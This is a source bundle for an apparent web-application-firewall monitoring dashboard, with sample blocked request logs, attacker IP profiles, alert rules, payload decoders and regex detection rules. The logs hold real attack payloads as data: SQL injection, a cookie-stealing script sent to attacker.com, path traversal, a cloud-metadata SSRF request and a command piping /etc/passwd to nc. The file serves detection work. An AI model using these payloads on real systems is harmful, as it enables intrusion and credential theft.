// src/data/sampleLogs.ts
var INITIAL_SAMPLE_LOGS = [
  // 1. SQL Injection Attack Cluster (IP: 185.220.101.5 - Tor Exit Node, DE)
  {
    id: "evt-sqli-001",
    timestamp: new Date(Date.now() - 1e3 * 60 * 3).toISOString(),
    clientIp: "185.220.101.5",
    method: "POST",
    uri: "/api/v1/auth/login",
    queryString: "",
    headers: {
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
      "Content-Type": "application/json",
      Host: "api.sentinelwatch.io",
      Accept: "*/*"
    },
    requestBody: `{"username":"admin' OR 1=1--","password":"password123"}`,
    statusCode: 403,
    action: "BLOCKED",
    responseSize: 520,
    userAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    attackCategory: "SQLi",
    severity: "CRITICAL",
    riskScore: 98,
    matchedRules: [
      {
        ruleId: "942100",
        ruleMessage: "SQLi: Common Attack Pattern (OR 1=1 / UNION SELECT)",
        category: "SQLi",
        severity: "CRITICAL",
        patternMatched: "admin' OR 1=1--",
        matchedParameter: "username"
      },
      {
        ruleId: "942180",
        ruleMessage: "SQLi: SQL Comment Injection Sequence",
        category: "SQLi",
        severity: "MEDIUM",
        patternMatched: "--"
      }
    ],
    country: "Germany",
    countryCode: "DE",
    city: "Frankfurt",
    isp: "M247 Ltd",
    asn: "AS202425",
    logFormat: "ModSecurity"
  },
  {
    id: "evt-sqli-002",
    timestamp: new Date(Date.now() - 1e3 * 60 * 7).toISOString(),
    clientIp: "185.220.101.5",
    method: "GET",
    uri: "/api/v1/users/search",
    queryString: "q=%27%20UNION%20SELECT%201%2Cusername%2Cpassword_hash%2Cemail%20FROM%20users--",
    headers: {
      "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:109.0)",
      Host: "api.sentinelwatch.io"
    },
    requestBody: "",
    statusCode: 403,
    action: "BLOCKED",
    responseSize: 480,
    userAgent: "Mozilla/5.0 (X11; Linux x86_64; rv:109.0)",
    attackCategory: "SQLi",
    severity: "CRITICAL",
    riskScore: 100,
    matchedRules: [
      {
        ruleId: "942100",
        ruleMessage: "SQLi: Common Attack Pattern (OR 1=1 / UNION SELECT)",
        category: "SQLi",
        severity: "CRITICAL",
        patternMatched: "UNION SELECT 1,username,password_hash",
        matchedParameter: "q"
      }
    ],
    country: "Germany",
    countryCode: "DE",
    city: "Frankfurt",
    isp: "M247 Ltd",
    asn: "AS202425",
    logFormat: "ModSecurity"
  },
  {
    id: "evt-sqli-003",
    timestamp: new Date(Date.now() - 1e3 * 60 * 12).toISOString(),
    clientIp: "185.220.101.5",
    method: "GET",
    uri: "/api/v1/products/item",
    queryString: "id=1025%20AND%20(SELECT%206382%20FROM%20(SELECT(SLEEP(5)))a)",
    headers: {
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
      Host: "api.sentinelwatch.io"
    },
    requestBody: "",
    statusCode: 403,
    action: "BLOCKED",
    responseSize: 420,
    userAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
    attackCategory: "SQLi",
    severity: "CRITICAL",
    riskScore: 95,
    matchedRules: [
      {
        ruleId: "942120",
        ruleMessage: "SQLi: Blind & Time-Based Injection (SLEEP / BENCHMARK)",
        category: "SQLi",
        severity: "CRITICAL",
        patternMatched: "SLEEP(5)",
        matchedParameter: "id"
      }
    ],
    country: "Germany",
    countryCode: "DE",
    city: "Frankfurt",
    isp: "M247 Ltd",
    asn: "AS202425",
    logFormat: "AWS_WAF"
  },
  // 2. Cross-Site Scripting (XSS) Attack Cluster (IP: 103.251.167.12 - Proxy, VN)
  {
    id: "evt-xss-001",
    timestamp: new Date(Date.now() - 1e3 * 60 * 18).toISOString(),
    clientIp: "103.251.167.12",
    method: "POST",
    uri: "/api/v1/comments",
    queryString: "",
    headers: {
      "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
      "Content-Type": "application/json",
      Host: "api.sentinelwatch.io"
    },
    requestBody: `{"comment":"Great product! <script>fetch('http://attacker.com/steal?c='+document.cookie)<\/script>"}`,
    statusCode: 403,
    action: "BLOCKED",
    responseSize: 610,
    userAgent: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
    attackCategory: "XSS",
    severity: "CRITICAL",
    riskScore: 92,
    matchedRules: [
      {
        ruleId: "941100",
        ruleMessage: "XSS: HTML Script Tag or JavaScript URI Injection",
        category: "XSS",
        severity: "CRITICAL",
        patternMatched: "<script>fetch(",
        matchedParameter: "comment"
      },
      {
        ruleId: "941150",
        ruleMessage: "XSS: DOM Manipulation & Cookie Theft Attempt",
        category: "XSS",
        severity: "HIGH",
        patternMatched: "document.cookie"
      }
    ],
    country: "Vietnam",
    countryCode: "VN",
    city: "Hanoi",
    isp: "Viettel Group",
    asn: "AS7552",
    logFormat: "ModSecurity"
  },
  {
    id: "evt-xss-002",
    timestamp: new Date(Date.now() - 1e3 * 60 * 25).toISOString(),
    clientIp: "103.251.167.12",
    method: "GET",
    uri: "/profile/avatar",
    queryString: "name=%3Csvg%2Fonload%3Dalert%28document.domain%29%3E",
    headers: {
      "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
      Host: "api.sentinelwatch.io"
    },
    requestBody: "",
    statusCode: 403,
    action: "BLOCKED",
    responseSize: 450,
    userAgent: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
    attackCategory: "XSS",
    severity: "HIGH",
    riskScore: 88,
    matchedRules: [
      {
        ruleId: "941120",
        ruleMessage: "XSS: Inline Event Handler Injection (onerror/onload/onclick)",
        category: "XSS",
        severity: "HIGH",
        patternMatched: "<svg/onload=alert(",
        matchedParameter: "name"
      }
    ],
    country: "Vietnam",
    countryCode: "VN",
    city: "Hanoi",
    isp: "Viettel Group",
    asn: "AS7552",
    logFormat: "NGINX_Combined"
  },
  // 3. Path Traversal & LFI (IP: 45.154.255.88 - Botnet, RU)
  {
    id: "evt-lfi-001",
    timestamp: new Date(Date.now() - 1e3 * 60 * 34).toISOString(),
    clientIp: "45.154.255.88",
    method: "GET",
    uri: "/download/report",
    queryString: "file=..%2F..%2F..%2F..%2Fetc%2Fpasswd",
    headers: {
      "User-Agent": "Python-urllib/3.10",
      Host: "api.sentinelwatch.io"
    },
    requestBody: "",
    statusCode: 403,
    action: "BLOCKED",
    responseSize: 390,
    userAgent: "Python-urllib/3.10",
    attackCategory: "Path Traversal",
    severity: "CRITICAL",
    riskScore: 96,
    matchedRules: [
      {
        ruleId: "930100",
        ruleMessage: "Path Traversal: Directory Traversal Sequence (../)",
        category: "Path Traversal",
        severity: "HIGH",
        patternMatched: "../../../../"
      },
      {
        ruleId: "930110",
        ruleMessage: "LFI: Sensitive System File Access (/etc/passwd, win.ini)",
        category: "Path Traversal",
        severity: "CRITICAL",
        patternMatched: "/etc/passwd",
        matchedParameter: "file"
      }
    ],
    country: "Russia",
    countryCode: "RU",
    city: "Moscow",
    isp: "Chudonet LLC",
    asn: "AS200000",
    logFormat: "ModSecurity"
  },
  {
    id: "evt-lfi-002",
    timestamp: new Date(Date.now() - 1e3 * 60 * 42).toISOString(),
    clientIp: "45.154.255.88",
    method: "GET",
    uri: "/view",
    queryString: "doc=C%3A%5CWindows%5Cwin.ini",
    headers: {
      "User-Agent": "Python-urllib/3.10",
      Host: "api.sentinelwatch.io"
    },
    requestBody: "",
    statusCode: 403,
    action: "BLOCKED",
    responseSize: 380,
    userAgent: "Python-urllib/3.10",
    attackCategory: "Path Traversal",
    severity: "CRITICAL",
    riskScore: 94,
    matchedRules: [
      {
        ruleId: "930110",
        ruleMessage: "LFI: Sensitive System File Access (/etc/passwd, win.ini)",
        category: "Path Traversal",
        severity: "CRITICAL",
        patternMatched: "C:\\Windows\\win.ini",
        matchedParameter: "doc"
      }
    ],
    country: "Russia",
    countryCode: "RU",
    city: "Moscow",
    isp: "Chudonet LLC",
    asn: "AS200000",
    logFormat: "AWS_WAF"
  },
  // 4. Server-Side Request Forgery (SSRF) (IP: 198.51.100.42 - Scanner, US)
  {
    id: "evt-ssrf-001",
    timestamp: new Date(Date.now() - 1e3 * 60 * 55).toISOString(),
    clientIp: "198.51.100.42",
    method: "POST",
    uri: "/api/v1/webhook/register",
    queryString: "",
    headers: {
      "User-Agent": "Go-http-client/1.1",
      "Content-Type": "application/json",
      Host: "api.sentinelwatch.io"
    },
    requestBody: '{"callback_url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}',
    statusCode: 403,
    action: "BLOCKED",
    responseSize: 510,
    userAgent: "Go-http-client/1.1",
    attackCategory: "SSRF",
    severity: "CRITICAL",
    riskScore: 99,
    matchedRules: [
      {
        ruleId: "932100",
        ruleMessage: "SSRF: Cloud Provider IMDS Metadata Endpoint Access (169.254.169.254)",
        category: "SSRF",
        severity: "CRITICAL",
        patternMatched: "169.254.169.254",
        matchedParameter: "callback_url"
      }
    ],
    country: "United States",
    countryCode: "US",
    city: "Ashburn",
    isp: "Amazon.com Inc.",
    asn: "AS16509",
    logFormat: "ModSecurity"
  },
  // 5. Command Injection / RCE (IP: 91.240.118.172 - Malicious Host, NL)
  {
    id: "evt-rce-001",
    timestamp: new Date(Date.now() - 1e3 * 60 * 70).toISOString(),
    clientIp: "91.240.118.172",
    method: "POST",
    uri: "/api/v1/network/ping",
    queryString: "",
    headers: {
      "User-Agent": "curl/7.68.0",
      "Content-Type": "application/x-www-form-urlencoded",
      Host: "api.sentinelwatch.io"
    },
    requestBody: "host=127.0.0.1%20%3B%20cat%20%2Fetc%2Fpasswd%20%7C%20nc%2091.240.118.172%204444",
    statusCode: 403,
    action: "BLOCKED",
    responseSize: 490,
    userAgent: "curl/7.68.0",
    attackCategory: "Command Injection",
    severity: "CRITICAL",
    riskScore: 100,
    matchedRules: [
      {
        ruleId: "932110",
        ruleMessage: "RCE: OS Shell Command Execution Chain (cat, whoami, id)",
        category: "Command Injection",
        severity: "CRITICAL",
        patternMatched: "; cat /etc/passwd",
        matchedParameter: "host"
      }
    ],
    country: "Netherlands",
    countryCode: "NL",
    city: "Amsterdam",
    isp: "Hostinger International",
    asn: "AS47583",
    logFormat: "ModSecurity"
  },
  // 6. Automated Scanner / Bot (IP: 194.26.29.110 - Known Scanner, CN)
  {
    id: "evt-bot-001",
    timestamp: new Date(Date.now() - 1e3 * 60 * 85).toISOString(),
    clientIp: "194.26.29.110",
    method: "GET",
    uri: "/wp-admin/setup-config.php",
    queryString: "",
    headers: {
      "User-Agent": "sqlmap/1.6#stable (https://sqlmap.org)",
      Host: "api.sentinelwatch.io"
    },
    requestBody: "",
    statusCode: 403,
    action: "BLOCKED",
    responseSize: 340,
    userAgent: "sqlmap/1.6#stable (https://sqlmap.org)",
    attackCategory: "Scanner / Bot",
    severity: "HIGH",
    riskScore: 82,
    matchedRules: [
      {
        ruleId: "913100",
        ruleMessage: "Bot Detection: Known Security Vulnerability Scanner User-Agent",
        category: "Scanner / Bot",
        severity: "HIGH",
        patternMatched: "sqlmap"
      }
    ],
    country: "China",
    countryCode: "CN",
    city: "Beijing",
    isp: "CHINANET-BACKBONE",
    asn: "AS4134",
    logFormat: "NGINX_Combined"
  },
  {
    id: "evt-bot-002",
    timestamp: new Date(Date.now() - 1e3 * 60 * 92).toISOString(),
    clientIp: "194.26.29.110",
    method: "GET",
    uri: "/phpmyadmin/index.php",
    queryString: "",
    headers: {
      "User-Agent": "Mozilla/5.0 (Nikto/2.1.6)",
      Host: "api.sentinelwatch.io"
    },
    requestBody: "",
    statusCode: 403,
    action: "BLOCKED",
    responseSize: 340,
    userAgent: "Mozilla/5.0 (Nikto/2.1.6)",
    attackCategory: "Scanner / Bot",
    severity: "HIGH",
    riskScore: 80,
    matchedRules: [
      {
        ruleId: "913100",
        ruleMessage: "Bot Detection: Known Security Vulnerability Scanner User-Agent",
        category: "Scanner / Bot",
        severity: "HIGH",
        patternMatched: "nikto"
      }
    ],
    country: "China",
    countryCode: "CN",
    city: "Beijing",
    isp: "CHINANET-BACKBONE",
    asn: "AS4134",
    logFormat: "NGINX_Combined"
  },
  // 7. Legitimate Benign Requests
  {
    id: "evt-benign-001",
    timestamp: new Date(Date.now() - 1e3 * 60 * 2).toISOString(),
    clientIp: "72.14.201.2",
    method: "GET",
    uri: "/api/v1/products",
    queryString: "category=electronics&page=1",
    headers: {
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0",
      Host: "api.sentinelwatch.io"
    },
    requestBody: "",
    statusCode: 200,
    action: "ALLOWED",
    responseSize: 4520,
    userAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0",
    attackCategory: "Benign",
    severity: "BENIGN",
    riskScore: 0,
    matchedRules: [],
    country: "United States",
    countryCode: "US",
    city: "Mountain View",
    isp: "Google LLC",
    asn: "AS15169",
    logFormat: "NGINX_Combined"
  },
  {
    id: "evt-benign-002",
    timestamp: new Date(Date.now() - 1e3 * 60 * 5).toISOString(),
    clientIp: "72.14.201.2",
    method: "POST",
    uri: "/api/v1/cart/checkout",
    queryString: "",
    headers: {
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0",
      "Content-Type": "application/json",
      Host: "api.sentinelwatch.io"
    },
    requestBody: '{"cartId":"c-9921","shipping":"express","promoCode":"SUMMER2026"}',
    statusCode: 200,
    action: "ALLOWED",
    responseSize: 1840,
    userAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0",
    attackCategory: "Benign",
    severity: "BENIGN",
    riskScore: 0,
    matchedRules: [],
    country: "United States",
    countryCode: "US",
    city: "Mountain View",
    isp: "Google LLC",
    asn: "AS15169",
    logFormat: "NGINX_Combined"
  }
];
var INITIAL_IP_PROFILES = [
  {
    ip: "185.220.101.5",
    country: "Germany",
    countryCode: "DE",
    city: "Frankfurt",
    isp: "M247 Ltd",
    asn: "AS202425",
    riskScore: 100,
    totalRequests: 3,
    blockedRequests: 3,
    attackCount: 3,
    firstSeen: new Date(Date.now() - 1e3 * 60 * 120).toISOString(),
    lastSeen: new Date(Date.now() - 1e3 * 60 * 3).toISOString(),
    categories: ["SQLi"],
    threatTags: ["Tor Exit Node", "Sustained SQLi", "High Risk IP", "Malicious Actor"],
    status: "ACTIVE_ATTACKER"
  },
  {
    ip: "103.251.167.12",
    country: "Vietnam",
    countryCode: "VN",
    city: "Hanoi",
    isp: "Viettel Group",
    asn: "AS7552",
    riskScore: 96,
    totalRequests: 2,
    blockedRequests: 2,
    attackCount: 2,
    firstSeen: new Date(Date.now() - 1e3 * 60 * 180).toISOString(),
    lastSeen: new Date(Date.now() - 1e3 * 60 * 18).toISOString(),
    categories: ["XSS"],
    threatTags: ["Open Proxy", "DOM XSS Payload", "High Risk IP"],
    status: "INVESTIGATING"
  },
  {
    ip: "45.154.255.88",
    country: "Russia",
    countryCode: "RU",
    city: "Moscow",
    isp: "Chudonet LLC",
    asn: "AS200000",
    riskScore: 100,
    totalRequests: 2,
    blockedRequests: 2,
    attackCount: 2,
    firstSeen: new Date(Date.now() - 1e3 * 60 * 240).toISOString(),
    lastSeen: new Date(Date.now() - 1e3 * 60 * 34).toISOString(),
    categories: ["Path Traversal"],
    threatTags: ["Botnet Node", "LFI Exploitation", "Known Malicious Subnet"],
    status: "ACTIVE_ATTACKER"
  },
  {
    ip: "198.51.100.42",
    country: "United States",
    countryCode: "US",
    city: "Ashburn",
    isp: "Amazon.com Inc.",
    asn: "AS16509",
    riskScore: 100,
    totalRequests: 1,
    blockedRequests: 1,
    attackCount: 1,
    firstSeen: new Date(Date.now() - 1e3 * 60 * 90).toISOString(),
    lastSeen: new Date(Date.now() - 1e3 * 60 * 55).toISOString(),
    categories: ["SSRF"],
    threatTags: ["Cloud IMDS Probe", "AWS Credential Exfiltration Attempt"],
    status: "BLOCKED"
  },
  {
    ip: "91.240.118.172",
    country: "Netherlands",
    countryCode: "NL",
    city: "Amsterdam",
    isp: "Hostinger International",
    asn: "AS47583",
    riskScore: 100,
    totalRequests: 2,
    blockedRequests: 1,
    attackCount: 1,
    firstSeen: new Date(Date.now() - 1e3 * 60 * 150).toISOString(),
    lastSeen: new Date(Date.now() - 1e3 * 60 * 5).toISOString(),
    categories: ["Command Injection"],
    threatTags: ["RCE Attempt", "Reverse Shell Primitive", "Critical Threat"],
    status: "BLOCKED"
  },
  {
    ip: "194.26.29.110",
    country: "China",
    countryCode: "CN",
    city: "Beijing",
    isp: "CHINANET-BACKBONE",
    asn: "AS4134",
    riskScore: 86,
    totalRequests: 2,
    blockedRequests: 2,
    attackCount: 2,
    firstSeen: new Date(Date.now() - 1e3 * 60 * 300).toISOString(),
    lastSeen: new Date(Date.now() - 1e3 * 60 * 85).toISOString(),
    categories: ["Scanner / Bot"],
    threatTags: ["Automated Vulnerability Scanner", "SQLMap / Nikto Agent"],
    status: "INVESTIGATING"
  }
];
var INITIAL_ALERT_RULES = [
  {
    id: "rule-01",
    name: "High-Velocity SQL Injection Attempt",
    description: "Triggers when a single IP issues more than 3 SQLi payloads within 10 minutes.",
    categoryFilter: "SQLi",
    severityFilter: "ANY",
    thresholdCount: 3,
    timeWindowMinutes: 10,
    action: "AUTO_BLOCK_IP",
    enabled: true,
    triggerCount: 8,
    createdDate: "2026-07-01"
  },
  {
    id: "rule-02",
    name: "Critical SSRF Cloud IMDS Probe",
    description: "Immediate alert on any attempt targeting AWS/GCP/Azure internal metadata IPs.",
    categoryFilter: "SSRF",
    severityFilter: "CRITICAL",
    thresholdCount: 1,
    timeWindowMinutes: 5,
    action: "NOTIFY_SOC",
    enabled: true,
    triggerCount: 3,
    createdDate: "2026-07-02"
  },
  {
    id: "rule-03",
    name: "OS Command Execution (RCE) Flag",
    description: "Triggers on any detected shell command injection attempt regardless of volume.",
    categoryFilter: "Command Injection",
    severityFilter: "CRITICAL",
    thresholdCount: 1,
    timeWindowMinutes: 15,
    action: "AUTO_BLOCK_IP",
    enabled: true,
    triggerCount: 5,
    createdDate: "2026-07-05"
  },
  {
    id: "rule-04",
    name: "Vulnerability Scanner Flood",
    description: "Detects automated scanners (Nikto/sqlmap/Nmap) generating > 10 requests/min.",
    categoryFilter: "Scanner / Bot",
    severityFilter: "HIGH",
    thresholdCount: 10,
    timeWindowMinutes: 5,
    action: "NOTIFY_SOC",
    enabled: true,
    triggerCount: 12,
    createdDate: "2026-07-10"
  }
];
var INITIAL_TRIGGERED_ALERTS = [
  {
    id: "trig-001",
    ruleId: "rule-01",
    ruleName: "High-Velocity SQL Injection Attempt",
    severity: "CRITICAL",
    triggeredAt: new Date(Date.now() - 1e3 * 60 * 3).toISOString(),
    clientIp: "185.220.101.5",
    message: "IP 185.220.101.5 generated 3 SQL Injection payloads targeting /api/v1/auth/login and /api/v1/users/search within 10 minutes.",
    matchedEventsCount: 3,
    status: "NEW"
  },
  {
    id: "trig-002",
    ruleId: "rule-02",
    ruleName: "Critical SSRF Cloud IMDS Probe",
    severity: "CRITICAL",
    triggeredAt: new Date(Date.now() - 1e3 * 60 * 55).toISOString(),
    clientIp: "198.51.100.42",
    message: "IP 198.51.100.42 attempted cloud metadata credential exfiltration (169.254.169.254) via /api/v1/webhook/register.",
    matchedEventsCount: 1,
    status: "INVESTIGATING"
  },
  {
    id: "trig-003",
    ruleId: "rule-03",
    ruleName: "OS Command Execution (RCE) Flag",
    severity: "CRITICAL",
    triggeredAt: new Date(Date.now() - 1e3 * 60 * 70).toISOString(),
    clientIp: "91.240.118.172",
    message: "IP 91.240.118.172 attempted OS command execution (; cat /etc/passwd | nc ...) via /api/v1/network/ping.",
    matchedEventsCount: 1,
    status: "RESOLVED",
    notes: "IP permanently added to edge firewall blocklist."
  }
];

// src/utils/decoder.ts
function safeUrlDecode(str) {
  try {
    const decoded = decodeURIComponent(str.replace(/\+/g, " "));
    return decoded;
  } catch {
    return str;
  }
}
function safeBase64Decode(str) {
  const cleaned = str.trim();
  if (!/^[A-Za-z0-9+/=]{8,}$/.test(cleaned)) {
    return null;
  }
  try {
    const decoded = atob(cleaned);
    if (/[\x20-\x7E\s]{4,}/.test(decoded)) {
      return decoded;
    }
  } catch {
    return null;
  }
  return null;
}
function safeHexDecode(str) {
  try {
    return str.replace(
      /\\x([0-9a-fA-F]{2})/g,
      (_, hex) => String.fromCharCode(parseInt(hex, 16))
    ).replace(
      /0x([0-9a-fA-F]{2})/g,
      (_, hex) => String.fromCharCode(parseInt(hex, 16))
    );
  } catch {
    return str;
  }
}
function safeUnicodeDecode(str) {
  try {
    return str.replace(
      /\\u([0-9a-fA-F]{4})/g,
      (_, hex) => String.fromCharCode(parseInt(hex, 16))
    ).replace(
      /&#x([0-9a-fA-F]{1,4});/g,
      (_, hex) => String.fromCharCode(parseInt(hex, 16))
    ).replace(
      /&#([0-9]{1,5});/g,
      (_, dec) => String.fromCharCode(parseInt(dec, 10))
    );
  } catch {
    return str;
  }
}
function extractBase64Blobs(text) {
  const candidates = text.match(/[A-Za-z0-9+/]{16,}={0,2}/g) || [];
  const decoded = [];
  for (const candidate of candidates) {
    const out = safeBase64Decode(candidate);
    if (out && out.length >= 4 && decoded.indexOf(out) === -1) {
      decoded.push(out);
    }
  }
  return decoded;
}
function buildPayloadViews(rawPayload, maxUrlDepth = 4) {
  const views = [{ label: "raw", content: rawPayload }];
  let current = rawPayload;
  for (let i = 1; i <= maxUrlDepth; i++) {
    const next = safeUrlDecode(current);
    if (next === current) break;
    views.push({ label: `url-${i}`, content: next });
    current = next;
  }
  const hex = safeHexDecode(safeUnicodeDecode(current));
  if (hex !== current) {
    views.push({ label: "hex-unicode", content: hex });
  }
  const rawBlobs = extractBase64Blobs(rawPayload);
  const nestedBlobs = extractBase64Blobs(current).filter((b) => rawBlobs.indexOf(b) === -1);
  const blobs = rawBlobs.concat(nestedBlobs);
  if (blobs.length > 0) {
    views.push({ label: "base64", content: blobs.join(" ") });
  }
  return views;
}

// src/utils/classifier.ts
var sevRank = {
  CRITICAL: 5,
  HIGH: 4,
  MEDIUM: 3,
  LOW: 2,
  BENIGN: 1
};
function getHeader(headers, name) {
  const lower = name.toLowerCase();
  for (const key of Object.keys(headers)) {
    if (key.toLowerCase() === lower) return headers[key];
  }
  return void 0;
}
var DETECTION_RULES = [
  // ------------------------------------------------------------------ SQLi
  {
    id: "942100",
    attackType: "SQL Injection (Tautology / UNION)",
    category: "SQLi",
    msg: "SQLi: Common Attack Pattern (OR 1=1 / UNION SELECT)",
    pattern: /(union\s+select|select\s+.*?\s+from|or\s+['"]?1['"]?\s*=\s*['"]?1|and\s+['"]?1['"]?\s*=\s*['"]?1|'\s*or\s*')/i,
    sev: "CRITICAL",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "A classic SQL injection tautology or UNION-based data exfiltration pattern was detected in the request.",
    mitigation: "Use parameterized queries/prepared statements for all database access and validate input strictly.",
    confidence: 85,
    target: "url"
  },
  {
    id: "942110",
    attackType: "SQL Injection (Quoted Tautology)",
    category: "SQLi",
    msg: "SQLi: Quoted Boolean Bypass (OR/AND in string literal)",
    pattern: /(['"])\s*(or|and)\s+['"]?\s*\w+\s*['"]?\s*=\s*['"]?\s*\w+\s*['"]?/i,
    sev: "HIGH",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "A boolean-based SQL injection placed inside a quoted string literal, typically used to bypass authentication or filter logic.",
    mitigation: "Never concatenate user input into SQL. Use parameterized queries and enforce least-privilege DB accounts.",
    confidence: 86,
    target: "url"
  },
  {
    id: "942120",
    attackType: "SQL Injection (Blind / Time-based)",
    category: "SQLi",
    msg: "SQLi: Blind & Time-Based Injection (SLEEP / BENCHMARK)",
    pattern: /(sleep\(\d+\)|benchmark\(\d+,|pg_sleep|waitfor\s+delay)/i,
    sev: "CRITICAL",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "Blind SQL injection using time-delay primitives (SLEEP, BENCHMARK, pg_sleep, WAITFOR DELAY) to infer data one bit at a time.",
    mitigation: "Parameterize queries, rate-limit error responses, and block requests containing delay functions.",
    confidence: 94,
    target: "url"
  },
  {
    id: "942130",
    attackType: "SQL Injection (Stacked Queries)",
    category: "SQLi",
    msg: "SQLi: Stacked Query Execution (;DROP/;DELETE/;UPDATE)",
    pattern: /;\s*(drop|delete|update|insert|alter|exec|truncate|create)\b/i,
    sev: "CRITICAL",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "A stacked-query injection attempt that executes additional SQL statements (DROP, DELETE, UPDATE, etc.) after the original query.",
    mitigation: "Disallow multiple statements per prepared query and restrict DB privileges to least-permission roles.",
    confidence: 92,
    target: "url"
  },
  {
    id: "942150",
    attackType: "SQL Injection (Schema Probe)",
    category: "SQLi",
    msg: "SQLi: Schema Probe & Admin Table Access",
    pattern: /(information_schema|sys\.tables|pg_catalog|sys\.objects|drop\s+table|insert\s+into)/i,
    sev: "HIGH",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "An attacker probing database schema or administrative tables (information_schema, sys.tables, pg_catalog) to map the backend.",
    mitigation: "Restrict DB access from application accounts and log/alert on unexpected schema metadata queries.",
    confidence: 88,
    target: "url"
  },
  {
    id: "942160",
    attackType: "SQL Injection (Error-based)",
    category: "SQLi",
    msg: "SQLi: Database Error Signature Leakage",
    pattern: /(mysql_fetch_array|ORA-[0-9]{5}|PostgreSQL\s+.*ERROR|SQLite.*syntax error|Microsoft.*OLE DB|unclosed quotation mark|you have an error in your sql)/i,
    sev: "HIGH",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "Error-based SQL injection payload designed to force the database to echo data inside error messages.",
    mitigation: "Disable verbose database errors in production responses and parameterize all queries.",
    confidence: 87,
    target: "url"
  },
  {
    id: "942180",
    attackType: "SQL Injection (Comment Sequence)",
    category: "SQLi",
    msg: "SQLi: SQL Comment Injection Sequence",
    pattern: /(--\s*$|\/\*.*?\*\/|#\s*$)/i,
    sev: "MEDIUM",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "A SQL comment terminator (--, /* */, #) used to truncate the query tail \u2014 a common SQLi support signature.",
    mitigation: "Treat the signature as supporting evidence only; require parameterized queries to fully neutralize SQLi.",
    confidence: 68,
    target: "url"
  },
  // ------------------------------------------------------------------ XSS
  {
    id: "941100",
    attackType: "Cross-Site Scripting (Script Tag / JS URI)",
    category: "XSS",
    msg: "XSS: HTML Script Tag or JavaScript URI Injection",
    pattern: /(<script[^>]*>|javascript:|data:text\/html)/i,
    sev: "CRITICAL",
    mitreTechnique: "T1059.007",
    mitreName: "Command and Scripting Interpreter: JavaScript",
    description: "A direct script injection (<script>), javascript: URI, or data:text/html payload intended to execute in the victim browser.",
    mitigation: "Context-aware output encoding (HTML, attribute, JS, URL) plus a strict Content-Security-Policy without unsafe-inline.",
    confidence: 93,
    target: "url"
  },
  {
    id: "941120",
    attackType: "Cross-Site Scripting (Event Handler)",
    category: "XSS",
    msg: "XSS: Inline Event Handler Injection (onerror/onload/onclick)",
    pattern: /(onerror\s*=|onload\s*=|onclick\s*=|onmouseover\s*=|<svg[^>]*onload|<iframe[^>]*src)/i,
    sev: "HIGH",
    mitreTechnique: "T1059.007",
    mitreName: "Command and Scripting Interpreter: JavaScript",
    description: "XSS via inline HTML event handlers (onerror, onload, onclick, onmouseover) that fire when a crafted element renders.",
    mitigation: "Sanitize HTML input with an allowlist library and disable inline event handlers via CSP.",
    confidence: 88,
    target: "url"
  },
  {
    id: "941150",
    attackType: "Cross-Site Scripting (DOM Manipulation / Cookie Theft)",
    category: "XSS",
    msg: "XSS: DOM Manipulation & Cookie Theft Attempt",
    pattern: /(document\.cookie|eval\(|alert\(|prompt\(|window\.location)/i,
    sev: "HIGH",
    mitreTechnique: "T1059.007",
    mitreName: "Command and Scripting Interpreter: JavaScript",
    description: "Client-side script referencing DOM/cookie access primitives (document.cookie, eval, alert, window.location) for data theft or redirection.",
    mitigation: "Set HttpOnly+Secure cookies, apply CSP, and use a DOM XSS sanitizer for unsafe sinks.",
    confidence: 85,
    target: "url"
  },
  {
    id: "941160",
    attackType: "Cross-Site Scripting (Non-img Tag Vector)",
    category: "XSS",
    msg: "XSS: SVG/Body/Details/Video Event Vector",
    pattern: /(<svg[^>]*onload|<body[^>]*onload|<details[^>]*ontoggle|<math[^>]*onclick|<video[^>]*onerror|<audio[^>]*onerror)/i,
    sev: "HIGH",
    mitreTechnique: "T1189",
    mitreName: "Drive-by Compromise",
    description: "XSS vector abusing event handlers on non-img elements (SVG onload, <details ontoggle>, <video onerror>) that survive naive filters.",
    mitigation: "Use a hardened HTML sanitizer (e.g., DOMPurify) and CSP with script-src restrictions.",
    confidence: 87,
    target: "url"
  },
  {
    id: "941170",
    attackType: "Cross-Site Scripting (Embedded / Plugin Vector)",
    category: "XSS",
    msg: "XSS: iframe srcdoc / object data / embed src Injection",
    pattern: /(<iframe[^>]*srcdoc|<object[^>]*data\s*=|data:text\/javascript|vbscript:)/i,
    sev: "HIGH",
    mitreTechnique: "T1189",
    mitreName: "Drive-by Compromise",
    description: "XSS via embedded content elements (iframe srcdoc, object data, embed src) or alternative script URIs (data:/vbscript:).",
    mitigation: "Restrict plugin/embed elements via CSP and sanitize any user-controlled URLs against javascript:/data:/vbscript: schemes.",
    confidence: 86,
    target: "url"
  },
  // --------------------------------------- Path Traversal / LFI / RFI / XXE
  {
    id: "930100",
    attackType: "Path Traversal",
    category: "Path Traversal",
    msg: "Path Traversal: Directory Traversal Sequence (../)",
    pattern: /(\.\.\/|\.\.\\|%2e%2e%2f|%2e%2e\/)/i,
    sev: "HIGH",
